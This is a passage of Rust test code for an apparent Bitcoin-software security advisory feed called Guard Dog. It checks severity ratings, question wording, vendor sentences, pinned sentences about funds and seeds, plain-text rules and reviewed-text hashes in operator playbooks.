        Ok(Some((vendor, _))) if level == vendor => {
            editorial.then(|| "keeps the vendor's rating, so it is not editorial".to_owned())
        }
        Ok(Some((_, label))) => (!editorial
            || !reason.to_lowercase().contains(&label.to_lowercase()))
        .then(|| {
            format!("overrides the vendor's {label} rating without an editorial reason naming it")
        }),
        Ok(None) => (!editorial || reason.trim().is_empty()).then(|| {
            "has no vendor rating, so it must be marked editorial with a reason".to_owned()
        }),
    };
    let mut problems: Vec<String> = problem
        .map(|problem| format!("{id}: {problem}"))
        .into_iter()
        .collect();
    // A release whose notes rate each finding (BTCPay Server 2.4.7) has no
    // single vendor rating, but the editorial level is the highest it counts.
    if let Some(counts) = record["database_specific"]["vendor_severity_counts"].as_object() {
        let highest = LEVELS.iter().find(|level| {
            counts
                .get(**level)
                .and_then(Value::as_u64)
                .is_some_and(|count| count > 0)
        });
        if highest != Some(&level) {
            problems.push(format!(
                "{id}: rate it as the highest finding the vendor counted"
            ));
        }
    }
    problems
}

/// Questions for required conditions ask about the current state, and every
/// question about a running service asks which version.
fn question_problems(entry: &Value, record: &Value) -> Vec<String> {
    let id = entry["id"].as_str().unwrap_or_default();
    let conditions = record["database_specific"]["guard_dog"]["conditions"]
        .as_array()
        .unwrap();
    let mut problems = Vec::new();
    let questions = entry["questions"].as_array().unwrap();
    for (index, (question, condition)) in questions.iter().zip(conditions).enumerate() {
        let number = index + 1;
        let text = question["question"].as_str().unwrap_or_default();
        let required = condition.get("required") != Some(&json!(false));
        let opener = text.split_whitespace().next().unwrap_or_default();
        if required && !PRESENT_OPENERS.contains(&opener) {
            problems.push(format!(
                "{id} question {number}: a required condition's question must ask about now"
            ));
        }
        if required && PAST.is_match(text) {
            problems.push(format!(
                "{id} question {number}: a required condition's question adds a question about the past"
            ));
        }
        if condition["fact"] == "service_running" && !text.to_lowercase().contains("version") {
            problems.push(format!(
                "{id} question {number}: ask which version of the service is running"
            ));
        }
    }
    problems
}

/// Fixed labels for what is wrong with one step or question.
fn text_problems(text: &str) -> Vec<&'static str> {
    let mut problems = Vec::new();
    if REFUSED.is_match(text) {
        problems.push("a refused phrase");
    }
    // Plain words and punctuation only: no pipe, redirect, `$`, `&`, backtick,
    // bracket or backslash, so no command line or script can be spelled out.
    if !text
        .chars()
        .all(|c| c.is_ascii_alphanumeric() || " .,;:'\"()-/?!=".contains(c))
    {
        problems.push("a character outside plain text");
    }
    let lower = text.to_ascii_lowercase();
    if lower.contains("://") || lower.contains("www.") {
        problems.push(LINK);
    }
    // Addresses, keys, invoices and hashes are long runs of letters and digits.
    if text
        .split(|c: char| !c.is_ascii_alphanumeric())
        .any(|run| run.len() >= 26)
    {
        problems.push("a run of 26 or more letters and digits");
    }
    problems
}

/// `text` with each name in `PROPER_NAMES` read as the plain words beside it.
fn plain_names(text: &str) -> String {
    let mut text = text.to_owned();
    for (name, plain) in PROPER_NAMES {
        text = text.replace(name, plain);
    }
    text
}

fn secrets_named(text: &str) -> Vec<&'static str> {
    let text = plain_names(text);
    SECRETS
        .iter()
        .filter(|(_, pattern)| pattern.is_match(&text))
        .map(|(term, _)| *term)
        .collect()
}

/// The sentences of `text`: each ends at `.`, `?` or `!` followed by a space
/// or the end of the text, so versions, file names and addresses stay whole.
fn sentences(text: &str) -> Vec<&str> {
    let mut found = Vec::new();
    let mut start = 0;
    let mut chars = text.char_indices().peekable();
    while let Some((at, c)) = chars.next() {
        if matches!(c, '.' | '?' | '!') && chars.peek().is_none_or(|(_, next)| next.is_whitespace())
        {
            let end = at + c.len_utf8();
            let sentence = text[start..end].trim();
            if !sentence.is_empty() {
                found.push(sentence);
            }
            start = end;
        }
    }
    let rest = text[start..].trim();
    if !rest.is_empty() {
        found.push(rest);
    }
    found
}

/// Whether a sentence names funds, a seed, a passphrase or a credential, or
/// uses a word for moving funds or rotating a credential, alone or glued into
/// a command name. Links are left out (other rules hold them), and so are the
/// names in `PROPER_NAMES`.
fn sensitive(sentence: &str) -> bool {
    let text = plain_names(&LINKS.replace_all(sentence, " a link "));
    FUND_TALK.iter().any(|pattern| pattern.is_match(&text)) || !secrets_named(&text).is_empty()
}

/// Whether a sentence uses a word for moving funds or rotating a credential.
fn moves_or_rotates(sentence: &str) -> bool {
    let text = plain_names(sentence);
    MOVING.iter().any(|pattern| pattern.is_match(&text))
}

/// The vendor sentence in `form`, for what a money advisory involves and whose
/// advisory or instructions to follow.
fn vendor_sentence(form: VendorForm, thing: &str, vendor: &str) -> String {
    form.template()
        .replace("{thing}", thing)
        .replace("{vendor}", vendor)
}

/// Whether advisory `id`'s vendor published an advisory of its own: its feed
/// entry is a primary-source entry that names its primary source, and its
/// record cites an `ADVISORY` reference and does not say its primary source
/// could not be retrieved. Anything else, a missing entry or record included,
/// reads as no advisory, so the reader is sent to the vendor's own
/// instructions, never to an advisory that may not exist.
fn vendor_form(id: &str, feed: &Value, corpus: &BTreeMap<String, Value>) -> VendorForm {
    let named = first_by_id(feed).get(id).is_some_and(|entry| {
        entry["source_quality"] == "primary"
            && entry["primary_source"]
                .as_str()
                .is_some_and(|url| !url.trim().is_empty())
    });
    let cited = corpus.get(id).is_some_and(|record| {
        record["database_specific"]["primary_source_retrieved"] != false
            && record["references"].as_array().is_some_and(|references| {
                references
                    .iter()
                    .any(|reference| reference["type"] == "ADVISORY")
            })
    });
    if named && cited {
        VendorForm::Advisory
    } else {
        VendorForm::Instructions
    }
}

/// Money advisory `id`'s vendor sentence in the form `feed` and `corpus`
/// require (see `vendor_form`).
fn required_vendor_sentence(
    id: &str,
    feed: &Value,
    corpus: &BTreeMap<String, Value>,
) -> Option<String> {
    MONEY_CLASS
        .iter()
        .find(|(class_id, _, _)| *class_id == id)
        .map(|(_, thing, vendor)| vendor_sentence(vendor_form(id, feed, corpus), thing, vendor))
}

/// Advisory `id`'s vendor sentence in the form the documents on disk require.
fn vendor_sentence_of(id: &str) -> Option<String> {
    required_vendor_sentence(id, &load_feed(), &corpus())
}

/// Whether `sentence` is money advisory `id`'s vendor sentence in either form.
/// Which form a playbook needs is `money_class_problems`'s rule.
fn is_vendor_sentence(id: &str, sentence: &str) -> bool {
    MONEY_CLASS
        .iter()
        .filter(|(class_id, _, _)| *class_id == id)
        .any(|(_, thing, vendor)| {
            [VendorForm::Advisory, VendorForm::Instructions]
                .into_iter()
                .any(|form| vendor_sentence(form, thing, vendor) == sentence)
        })
}

fn is_money(id: &str) -> bool {
    MONEY_CLASS.iter().any(|(class_id, _, _)| *class_id == id)
}

/// Whether `sentence` is one of advisory `id`'s sentences in `kept`, or its
/// vendor sentence.
fn is_pinned(kept: &[(&str, &str)], id: &str, sentence: &str) -> bool {
    kept.iter()
        .any(|(kept_id, text)| *kept_id == id && *text == sentence)
        || is_vendor_sentence(id, sentence)
}

/// What is wrong with a kept list: a sentence that is not exactly one plain
/// sentence or names nothing that needs pinning, one that opens a clause with
/// a verb for moving funds, handling a seed or rotating a credential or tells
/// the reader what to do ("you can", "please", "do not"), a vendor sentence
/// (those come only from `MONEY_CLASS`), and a sentence kept twice.
fn kept_list_problems(list: &[(&str, &str)]) -> Vec<String> {
    let mut problems = Vec::new();
    let mut seen = BTreeSet::new();
    for (index, (id, sentence)) in list.iter().enumerate() {
        let place = format!("{id} kept sentence {}", index + 1);
        if sentences(sentence) != [*sentence] {
            problems.push(format!("{place}: not exactly one sentence"));
        }
        if !sensitive(sentence) {
            problems.push(format!("{place}: names nothing that needs pinning"));
        }
        for problem in text_problems(sentence) {
            problems.push(format!("{place}: {problem}"));
        }
        if clause_openers(sentence)
            .iter()
            .any(|opener| PROCEDURE_WORDS.is_match(opener))
        {
            problems.push(format!(
                "{place}: opens a clause with a verb for moving funds, handling a seed or rotating a credential"
            ));
        }
        if ADVICE.is_match(sentence) {
            problems.push(format!(
                "{place}: tells the reader what to do; a kept sentence states a fact, a check or a question"
            ));
        }
        if sentence.contains("own advisory") || sentence.contains("own instructions") {
            problems.push(format!(
                "{place}: a vendor sentence comes only from MONEY_CLASS"
            ));
        }
        if !seen.insert((*id, *sentence)) {
            problems.push(format!("{place}: kept twice"));
        }
    }
    problems
}

/// What is wrong with the money tables: an advisory listed twice, a word for
/// what it involves that is not in `THINGS`, a vendor sentence in either form
/// that is not one plain sentence, a required fact for an advisory outside the
/// class or one with a stopping point or timing, and an instruction in
/// `openers` beyond `MONEY_INSTRUCTIONS`.
fn money_list_problems(
    class: &[(&str, &str, &str)],
    facts: &[(&str, &str)],
    openers: &str,
) -> Vec<String> {
    let mut problems = Vec::new();
    let mut seen = BTreeSet::new();
    for (id, thing, vendor) in class {
        if !seen.insert(*id) {
            problems.push(format!("{id}: listed twice in MONEY_CLASS"));
        }
        if !THINGS.contains(thing) {
            problems.push(format!(
                "{id}: what it involves is not one of the reviewed words in THINGS"
            ));
        }
        let plain = |sentence: &String| {
            sentences(sentence) == [sentence.as_str()] && text_problems(sentence).is_empty()
        };
        if vendor.trim().is_empty()
            || ![VendorForm::Advisory, VendorForm::Instructions]
                .into_iter()
                .all(|form| plain(&vendor_sentence(form, thing, vendor)))
        {
            problems.push(format!(
                "{id}: its vendor sentence is not one plain sentence"
            ));
        }
    }
    for (id, fact) in facts {
        if !class.iter().any(|(class_id, _, _)| class_id == id) {
            problems.push(format!(
                "{id}: a required fact for an advisory outside MONEY_CLASS"
            ));
        }
        if sentences(fact) != [*fact] || STOPS.is_match(fact) {
            problems.push(format!(
                "{id}: a required fact is one sentence with no stopping point or timing"
            ));
        }
    }
    for word in openers.split_whitespace() {
        let instruction = INSTRUCTIONS.is_match(word)
            || PROCEDURE_WORDS.is_match(word)
            || MOVING.iter().any(|pattern| pattern.is_match(word));
        if instruction && !MONEY_INSTRUCTIONS.contains(&word) {
            problems.push(format!(
                "MONEY_OPENERS holds the instruction {word:?}, which a money advisory never gives"
            ));
        }
    }
    problems
}

/// Everything an operator reads from an entry: its steps, its questions, and
/// its notes (severity and editorial reasons, cited-source notes and target
/// names), each with its place.
fn operator_texts(entry: &Value) -> Vec<(String, &str)> {
    let mut texts: Vec<(String, &str)> = steps_of(entry)
        .into_iter()
        .enumerate()
        .map(|(index, step)| (format!("step {}", index + 1), step))
        .collect();
    for (index, question) in entry["questions"]
        .as_array()
        .into_iter()
        .flatten()
        .enumerate()
    {
        if let Some(text) = question["question"].as_str() {
            texts.push((format!("question {}", index + 1), text));
        }
    }
    let mut notes = vec![
        ("severity reason", &entry["severity"]["reason"]),
        ("editorial reason", &entry["severity"]["editorial_reason"]),
        ("secondary-source reason", &entry["secondary_source_reason"]),
        ("primary-source note", &entry["primary_source_note"]),
    ];
    for target in entry["targets"].as_array().into_iter().flatten() {
        notes.push(("target product", &target["product"]));
        notes.push(("target track", &target["track"]));
        notes.push(("target reason", &target["no_target_reason"]));
    }
    texts.extend(
        notes
            .into_iter()
            .filter_map(|(place, value)| Some((place.to_owned(), value.as_str()?))),
    );
    texts
}

/// The steps of a corpus record's own playbook. `gd-scan` shows them in its
/// report and alerts, so an operator reads them too.
fn corpus_steps(record: &Value) -> Vec<&str> {
    record["database_specific"]["guard_dog"]["playbook"]
        .as_array()
        .map(|steps| steps.iter().filter_map(Value::as_str).collect())
        .unwrap_or_default()
}

/// A document's entries by ID; the first of a repeated ID wins (the coverage
/// test refuses repeats).
fn first_by_id(document: &Value) -> BTreeMap<&str, &Value> {
    let mut entries = BTreeMap::new();
    for entry in document["entries"].as_array().into_iter().flatten() {
        entries
            .entry(entry["id"].as_str().unwrap_or_default())
            .or_insert(entry);
    }
    entries
}

/// Every text an operator reads, with its advisory and place: the feed's
/// steps, questions and notes, the index's inclusion reasons, and each corpus
/// record's own playbook and summary, which `gd-scan` shows.
fn all_texts<'a>(
    feed: &'a Value,
    index: &'a Value,
    corpus: &'a BTreeMap<String, Value>,
) -> Vec<(&'a str, String, &'a str)> {
    let mut texts = Vec::new();
    for entry in feed["entries"].as_array().into_iter().flatten() {
        let id = entry["id"].as_str().unwrap_or_default();
        texts.extend(
            operator_texts(entry)
                .into_iter()
                .map(|(place, text)| (id, place, text)),
        );
    }
    for entry in index["entries"].as_array().into_iter().flatten() {
        if let Some(reason) = entry["inclusion_reason"].as_str() {
            let id = entry["id"].as_str().unwrap_or_default();
            texts.push((id, "inclusion reason".to_owned(), reason));
        }
    }
    for (id, record) in corpus {
        texts.extend(
            corpus_steps(record)
                .into_iter()
                .enumerate()
                .map(|(index, step)| {
                    (
                        id.as_str(),
                        format!("corpus playbook step {}", index + 1),
                        step,
                    )
                }),
        );
        if let Some(summary) = record["summary"].as_str() {
            texts.push((id.as_str(), "corpus summary".to_owned(), summary));
        }
    }
    texts
}

/// Every sentence an operator reads that names funds, a seed, a passphrase or
/// a credential, or uses a word for moving funds or rotating a credential, and
/// is not one of its advisory's pinned sentences; every kept sentence no text
/// uses any more; and every kept advisory that no document has.
fn pinned_problems(feed: &Value, index: &Value, corpus: &BTreeMap<String, Value>) -> Vec<String> {
    let mut problems = Vec::new();
    let mut used = BTreeSet::new();
    let mut seen = BTreeSet::new();
    for (id, place, text) in all_texts(feed, index, corpus) {
        seen.insert(id.to_owned());
        for sentence in sentences(text) {
            if is_pinned(KEPT, id, sentence) {
                used.insert((id.to_owned(), sentence.to_owned()));
            } else if sensitive(sentence) {
                problems.push(format!("{id} {place}: {NOT_PINNED}"));
            }
        }
    }
    for (number, (id, sentence)) in KEPT.iter().enumerate() {
        if !used.contains(&((*id).to_owned(), (*sentence).to_owned())) {
            problems.push(format!(
                "{id}: kept sentence {} is no longer used; drop it from KEPT",
                number + 1
            ));
        }
    }
    let kept_ids: BTreeSet<&str> = KEPT.iter().map(|(id, _)| *id).collect();
    for id in kept_ids {
        if !seen.contains(id) {
            problems.push(format!("{id}: in KEPT but in no document"));
        }
    }
    problems
}

/// Rule (1) for every money advisory. Each playbook, in the feed and in the
/// corpus, holds its vendor sentence exactly once, before the first upgrade,
/// in the form `vendor_form` requires (the vendor's own advisory where it
/// published one, its own instructions where it did not), and each of its
/// `REQUIRED_FACTS` exactly once, also before the first upgrade. Outside the
/// vendor sentence no clause opens with a word outside `MONEY_OPENERS`, so the
/// only instructions are `MONEY_INSTRUCTIONS`, and no sentence holds a
/// stopping point or timing. Its questions ask for facts, never actions; the
/// vendor sentence, in either form, is in no question, note, inclusion reason
/// or summary; its inclusion reason holds no stopping point or timing; and
/// every reviewed money opener is still used.
fn money_class_problems(
    feed: &Value,
    index: &Value,
    corpus: &BTreeMap<String, Value>,
) -> Vec<String> {
    let entries = first_by_id(feed);
    let reasons = first_by_id(index);
    let openers: BTreeSet<&str> = MONEY_OPENERS.split_whitespace().collect();
    let mut used_openers = BTreeSet::new();
    let mut problems = Vec::new();
    for (id, thing, vendor) in MONEY_CLASS {
        let form = vendor_form(id, feed, corpus);
        let wrong_form = match form {
            VendorForm::Advisory => VENDOR_ADVISORY_EXISTS,
            VendorForm::Instructions => NO_VENDOR_ADVISORY,
        };
        let other = vendor_sentence(form.other(), thing, vendor);
        let vendor = vendor_sentence(form, thing, vendor);
        let documents = [
            (
                "feed playbook",
                "step",
                entries.get(id).map(|entry| steps_of(entry)),
            ),
            (
                "corpus playbook",
                "corpus playbook step",
                corpus.get(*id).map(corpus_steps),
            ),
        ];
        for (document, label, steps) in documents {
            let Some(steps) = steps else {
                problems.push(format!("{id}: no {document}"));
                continue;
            };
            let mut vendor_at = Vec::new();
            let mut upgrade_at = None;
            let mut facts: BTreeMap<&str, usize> = BTreeMap::new();
            let mut facts_at = Vec::new();
            for (index, step) in steps.iter().enumerate() {
                let place = format!("{id} {label} {}", index + 1);
                for (number, sentence) in sentences(step).into_iter().enumerate() {
                    if sentence == vendor {
                        vendor_at.push((index, number));
                        continue;
                    }
                    if sentence == other {
                        problems.push(format!("{place}: {wrong_form}"));
                        continue;
                    }
                    if REQUIRED_FACTS
                        .iter()
                        .any(|(fact_id, fact)| fact_id == id && *fact == sentence)
                    {
                        *facts.entry(sentence).or_default() += 1;
                        facts_at.push((index, number));
                    }
                    if STOPS.is_match(sentence) {
                        problems.push(format!("{place}: {STOP_OR_TIMING_LABEL}"));
                    }
                    let clause = clause_openers(sentence);
                    if clause
                        .iter()
                        .any(|opener| !openers.contains(opener.as_str()))
                    {
                        problems.push(format!("{place}: {MONEY_OPENER_LABEL}"));
                    }
                    if upgrade_at.is_none()
                        && clause
                            .iter()
                            .any(|opener| opener == "upgrade" || opener == "update")
                    {
                        upgrade_at = Some((index, number));
                    }
                    used_openers.extend(clause);
                }
            }
            match (vendor_at.as_slice(), upgrade_at) {
                ([at], Some(upgrade)) if *at < upgrade => {}
                ([_], Some(_)) => problems.push(format!(
                    "{id} {document}: the vendor sentence must come before the upgrade"
                )),
                ([_], None) => problems.push(format!("{id} {document}: no step names the upgrade")),
                _ => problems.push(format!(
                    "{id} {document}: needs its vendor sentence exactly once"
                )),
            }
            for (fact_id, fact) in REQUIRED_FACTS {
                if fact_id == id && facts.get(fact) != Some(&1) {
                    problems.push(format!(
                        "{id} {document}: must state each of its REQUIRED_FACTS once"
                    ));
                }
            }
            if upgrade_at.is_some_and(|upgrade| facts_at.iter().any(|at| *at > upgrade)) {
                problems.push(format!("{id} {document}: {FACT_AFTER_UPGRADE}"));
            }
        }
        let mut elsewhere = Vec::new();
        if let Some(entry) = entries.get(id) {
            elsewhere.extend(
                operator_texts(entry)
                    .into_iter()
                    .filter(|(place, _)| !place.starts_with("step ")),
            );
            for (index, question) in entry["questions"]
                .as_array()
                .into_iter()
                .flatten()
                .enumerate()
            {
                let text = question["question"].as_str().unwrap_or_default();
                let first = text.split_whitespace().next().unwrap_or_default();
                if !QUESTION_WORDS.contains(&first)
                    || STOPS.is_match(text)
                    || moves_or_rotates(text)
                {
                    problems.push(format!(
                        "{id} question {}: a money advisory's question asks only for a fact the matcher needs, never for an action",
                        index + 1
                    ));
                }
            }
        }
        if let Some(reason) = reasons
            .get(id)
            .and_then(|entry| entry["inclusion_reason"].as_str())
        {
            if STOPS.is_match(reason) {
                problems.push(format!("{id} inclusion reason: {STOP_OR_TIMING_LABEL}"));
            }
            elsewhere.push(("inclusion reason".to_owned(), reason));
        }
        if let Some(summary) = corpus
            .get(*id)
            .and_then(|record| record["summary"].as_str())
        {
            elsewhere.push(("corpus summary".to_owned(), summary));
        }
        for (place, text) in elsewhere {
            if sentences(text)
                .iter()
                .any(|sentence| *sentence == vendor || *sentence == other)
            {
                problems.push(format!(
                    "{id} {place}: the vendor sentence belongs only in the playbooks"
                ));
            }
        }
    }
    for word in openers {
        if !used_openers.contains(word) {
            problems.push(format!(
                "the money opener {word:?} is no longer used; drop it from MONEY_OPENERS"
            ));
        }
    }
    problems
}

/// The text rules for everything an operator reads, in the feed, the index
/// and the corpus: `text_problems` everywhere (links allowed only where a
/// source is cited); a secret named in a step or question, outside the vendor
/// sentence, only where `SECRETS_NAMED` allows it, a list that must match the
/// documents and holds only money advisories and `FEATURE_SECRETS`; and
/// outside the money class, no step or question that uses a word for moving
/// funds or rotating a credential.
fn text_rule_problems(
    feed: &Value,
    index: &Value,
    corpus: &BTreeMap<String, Value>,
) -> Vec<String> {
    let mut problems = Vec::new();
    let mut named = BTreeSet::new();
    for (id, place, text) in all_texts(feed, index, corpus) {
        let cites_a_source = place == "secondary-source reason" || place == "primary-source note";
        for problem in text_problems(text) {
            if !(cites_a_source && problem == LINK) {
                problems.push(format!("{id} {place}: {problem}"));
            }
        }
        let advice = place.starts_with("step ")
            || place.starts_with("question ")
            || place.starts_with("corpus playbook step ");
        if !advice {
            continue;
        }
        for sentence in sentences(text) {
            if is_vendor_sentence(id, sentence) {
                continue;
            }
            for secret in secrets_named(sentence) {
                if !SECRETS_NAMED.contains(&(id, secret)) {
                    problems.push(format!(
                        "{id} {place}: names a {secret}, which is not reviewed for this advisory"
                    ));
                }
                named.insert((id.to_owned(), secret));
            }
            if !is_money(id) && moves_or_rotates(sentence) {
                problems.push(format!(
                    "{id} {place}: uses a word for moving funds or rotating a credential outside a money advisory"
                ));
            }
        }
    }
    for (id, secret) in SECRETS_NAMED {
        if !named.contains(&((*id).to_owned(), *secret)) {
            problems.push(format!(
                "{id} no longer names a {secret}; drop it from SECRETS_NAMED"
            ));
        }
        if !is_money(id) && !FEATURE_SECRETS.contains(&(*id, *secret)) {
            problems.push(format!(
                "{id}: names a {secret} in its steps but is not in MONEY_CLASS"
            ));
        }
    }
    problems
}

fn steps_of(entry: &Value) -> Vec<&str> {
    entry["playbook"]
        .as_array()
        .map(|steps| steps.iter().filter_map(Value::as_str).collect())
        .unwrap_or_default()
}

/// The words that open each clause of a step, lowercased (see `STEP_OPENERS`).
fn clause_openers(step: &str) -> Vec<String> {
    let mut openers = Vec::new();
    let mut opening = true;
    for token in step.split_whitespace() {
        if token.starts_with('(') {
            opening = true;
        }
        let word = token
            .trim_matches(|c: char| !c.is_ascii_alphanumeric())
            .to_ascii_lowercase();
        if JOINERS.contains(&word.as_str()) {
            opening = true;
        } else if opening
            && !word.is_empty()
            && !word.starts_with(|c: char| c.is_ascii_digit())
            && !QUALIFIERS.contains(&word.as_str())
        {
            openers.push(word);
            opening = false;
        }
        if token.trim_end_matches(['"', '\'']).ends_with(')')
            || token
                .trim_end_matches(['"', '\'', ')'])
                .ends_with([',', ';', ':', '.', '?', '!'])
        {
            opening = true;
        }
    }
    openers
}

/// Every step clause, in the feed or in the corpus record's own playbook, that
/// opens with a word its advisory's reviewed steps never open one with, and
/// every reviewed opener no step uses any more. Pinned sentences are held word
/// for word, so their clauses are not counted.
fn opener_problems(feed: &Value, corpus: &BTreeMap<String, Value>) -> Vec<String> {
    let reviewed: BTreeMap<&str, BTreeSet<&str>> = STEP_OPENERS
        .iter()
        .map(|(id, words)| (*id, words.split_whitespace().collect()))
        .collect();
    let mut problems = Vec::new();
    let mut seen = BTreeSet::new();
    for entry in feed["entries"].as_array().unwrap() {
        let id = entry["id"].as_str().unwrap_or_default();
        let Some(allowed) = reviewed.get(id) else {
            problems.push(format!("{id}: no reviewed clause openers in STEP_OPENERS"));
            continue;
        };
        seen.insert(id);
        let mut used = BTreeSet::new();
        let corpus_playbook = corpus.get(id).map(corpus_steps).unwrap_or_default();
        for (label, steps) in [
            ("step", steps_of(entry)),
            ("corpus playbook step", corpus_playbook),
        ] {
            for (index, step) in steps.iter().enumerate() {
                let openers: Vec<String> = sentences(step)
                    .into_iter()
                    .filter(|sentence| !is_pinned(KEPT, id, sentence))
                    .flat_map(clause_openers)
                    .collect();
                if openers
                    .iter()
                    .any(|opener| !allowed.contains(opener.as_str()))
                {
                    problems.push(format!(
                        "{id} {label} {}: a clause opens with a word this advisory's reviewed steps never open one with",
                        index + 1
                    ));
                }
                used.extend(openers);
            }
        }
        for word in allowed {
            if !used.contains(*word) {
                problems.push(format!(
                    "{id}: the reviewed opener {word:?} is no longer used; drop it from STEP_OPENERS"
                ));
            }
        }
    }
    for id in reviewed.keys() {
        if !seen.contains(id) {
            problems.push(format!("{id}: in STEP_OPENERS but not in the feed"));
        }
    }
    problems
}

/// Coldcard's questions about the seed's origin ask which device and firmware
/// generated it, and when, never about the device in use now.
fn seed_origin_problems(entry: &Value) -> Vec<String> {
    let mut problems = Vec::new();
    let mut asked = BTreeSet::new();
    for (index, question) in entry["questions"]
        .as_array()
        .into_iter()
        .flatten()
        .enumerate()
    {
        let Some(fact) = question["fact"]
            .as_str()
            .filter(|fact| SEED_ORIGIN_FACTS.contains(fact))
        else {
            continue;
        };
        asked.insert(fact);
        let number = index + 1;
        let text = question["question"].as_str().unwrap_or_default();
        if !(GENERATED_WORDS.is_match(text) && text.contains("seed") && WHEN_WORD.is_match(text)) {
            problems.push(format!(
                "{COLDCARD} question {number}: ask which device and firmware generated the seed, and when"
            ));
        }
        if IN_USE.is_match(text) {
            problems.push(format!(
                "{COLDCARD} question {number}: asks about the device in use now, not the one that generated the seed"
            ));
        }
    }
    for fact in SEED_ORIGIN_FACTS {
        if !asked.contains(fact) {
            problems.push(format!("{COLDCARD}: no question for {fact}"));
        }
    }
    problems
}

/// Whether `text` says in Guard Dog's own voice that no money is or was lost,
/// or that a node comes back on its own (see `LOSS_OR_RECOVERY`). In a
/// sentence that opens with `ATTRIBUTION`, only what follows its first
/// clause is read. Links are left out.
fn claims_no_loss_or_recovery(text: &str) -> bool {
    let text = LINKS.replace_all(text, " a link ");
    sentences(&text).into_iter().any(|sentence| {
        let own_voice = if ATTRIBUTED.is_match(sentence) {
            sentence
                .find([',', ';', ':', '('])
                .map_or("", |at| &sentence[at..])
        } else {
            sentence
        };
        NO_LOSS.is_match(own_voice)
    })
}

/// Every operator-facing text that claims safety, or that nothing is at risk
/// or needs doing (see `ASSURANCE`), and every one that says in Guard Dog's
/// own voice that no money is lost or that a node comes back on its own (see
/// `LOSS_OR_RECOVERY`): the texts `all_texts` lists, and each corpus record's
/// details, which `REVIEWED_TEXT` pins as operator-facing too. Links are left
/// out; only cited-source fields may carry one.
fn assurance_problems(
    feed: &Value,
    index: &Value,
    corpus: &BTreeMap<String, Value>,
) -> Vec<String> {
    let mut texts = all_texts(feed, index, corpus);
    for (id, record) in corpus {
        if let Some(details) = record["details"].as_str() {
            texts.push((id.as_str(), "corpus details".to_owned(), details));
        }
    }
    let mut problems = Vec::new();
    for (id, place, text) in texts {
        if ASSURES.is_match(&LINKS.replace_all(text, " a link ")) {
            problems.push(format!("{id} {place}: {ASSURANCE_LABEL}"));
        }
        if claims_no_loss_or_recovery(text) {
            problems.push(format!("{id} {place}: {LOSS_OR_RECOVERY_LABEL}"));
        }
    }
    problems
}

/// The second line, whole: every problem with the kept list and the money
/// tables, every sentence about funds, seeds, passphrases or credentials
/// outside its advisory's pinned sentences, every money advisory that says
/// more than what is affected, the version check, the upgrade and its vendor
/// sentence, every clause that opens with an unreviewed word, every text rule
/// broken, and every text that claims safety or no risk.
fn safety_problems_with(
    feed: &Value,
    index: &Value,
    corpus: &BTreeMap<String, Value>,
) -> Vec<String> {
    let mut problems = kept_list_problems(KEPT);
    problems.extend(money_list_problems(
        MONEY_CLASS,
        REQUIRED_FACTS,
        MONEY_OPENERS,
    ));
    problems.extend(pinned_problems(feed, index, corpus));
    problems.extend(money_class_problems(feed, index, corpus));
    problems.extend(opener_problems(feed, corpus));
    problems.extend(text_rule_problems(feed, index, corpus));
    problems.extend(assurance_problems(feed, index, corpus));
    problems
}

/// The second line on `feed`, with the index and corpus on disk.
fn safety_problems(feed: &Value) -> Vec<String> {
    safety_problems_with(feed, &load_index(), &corpus())
}

/// `value` as text with object members in name order, so a hash does not
/// depend on how a file lists them. Strings are written as JSON strings.
fn canonical(value: &Value) -> String {
    match value {
        Value::Object(members) => {
            let mut names: Vec<&String> = members.keys().collect();
            names.sort();
            let members: Vec<String> = names
                .into_iter()
                .map(|name| {
                    format!(
                        "{}:{}",
                        Value::String(name.clone()),
                        canonical(&members[name])
                    )
                })
                .collect();
            format!("{{{}}}", members.join(","))
        }
        Value::Array(items) => {
            let items: Vec<String> = items.iter().map(canonical).collect();
            format!("[{}]", items.join(","))
        }
        other => other.to_string(),
    }
}

fn sha256_hex(text: &str) -> String {
    Sha256::digest(text.as_bytes())
        .iter()
        .map(|byte| format!("{byte:02x}"))
        .collect()
}

/// Advisory `id`'s operator-facing text, part by part in `PARTS` order, each
/// in its canonical form. A part a document lacks reads as `null`.
fn text_parts(
    id: &str,
    feed: &Value,
    index: &Value,
    corpus: &BTreeMap<String, Value>,
) -> [String; 6] {
    let entry = first_by_id(feed).get(id).copied();
    let row = first_by_id(index).get(id).copied();
    let record = corpus.get(id);
    let without = |value: Option<&Value>, names: &[&str]| {
        value.map_or(Value::Null, |value| {
            let mut rest = value.clone();
            if let Some(members) = rest.as_object_mut() {
                for name in names {
                    members.remove(*name);
                }
            }
            rest
        })
    };
    let member =
        |value: Option<&Value>, name: &str| value.map_or(Value::Null, |value| value[name].clone());
    [
        member(entry, "playbook"),
        member(entry, "questions"),
        without(entry, &["id", "playbook", "questions"]),
        without(row, &["id"]),
        record.map_or(Value::Null, |record| {
            record["database_specific"]["guard_dog"]["playbook"].clone()
        }),
        record.map_or(
            Value::Null,
            |record| json!({"summary": record["summary"], "details": record["details"]}),
        ),
    ]
    .map(|part| canonical(&part))
}

/// Every part of an advisory's operator-facing text whose hash differs from
/// its reviewed row in `table`, with the new hash; every advisory with no row;
/// every row given twice; and every row for an advisory no document has.
fn reviewed_text_problems(
    feed: &Value,
    index: &Value,
    corpus: &BTreeMap<String, Value>,
    table: &[(&str, [&str; 6])],
) -> Vec<String> {
    let mut problems = Vec::new();
    let mut ids: BTreeSet<&str> = first_by_id(feed).keys().copied().collect();
    ids.extend(first_by_id(index).keys().copied());
    ids.extend(corpus.keys().map(String::as_str));
    let mut rows = BTreeMap::new();
    for (id, hashes) in table {
        if rows.insert(*id, hashes).is_some() {
            problems.push(format!("{id}: listed twice in REVIEWED_TEXT"));
        }
        if !ids.contains(id) {
            problems.push(format!("{id}: in REVIEWED_TEXT but in no document"));
        }
    }
    for id in ids {
        let hashes = text_parts(id, feed, index, corpus).map(|part| sha256_hex(&part));
        let Some(reviewed) = rows.get(id) else {
            problems.push(format!(
                "{id}: no row in REVIEWED_TEXT; once its text is reviewed, add (\"{id}\", [\"{}\"])",
                hashes.join("\", \"")
            ));
            continue;
        };
        for ((part, hash), reviewed) in PARTS.iter().zip(&hashes).zip(reviewed.iter()) {
            if hash != reviewed {
                problems.push(format!(
                    "{id}: the {part} changed (sha256 {hash}); review the new wording, then update REVIEWED_TEXT in the same commit"
                ));
            }
        }
    }
    problems
}

#[test]
fn starter_feed_covers_the_reviewed_source_index() {
    let index = load_index();
    let feed = load_feed();
    assert_valid(&index_schema(), &index);
    let corpus = corpus();
    let problems = coverage_problems(&index, &feed, &corpus);
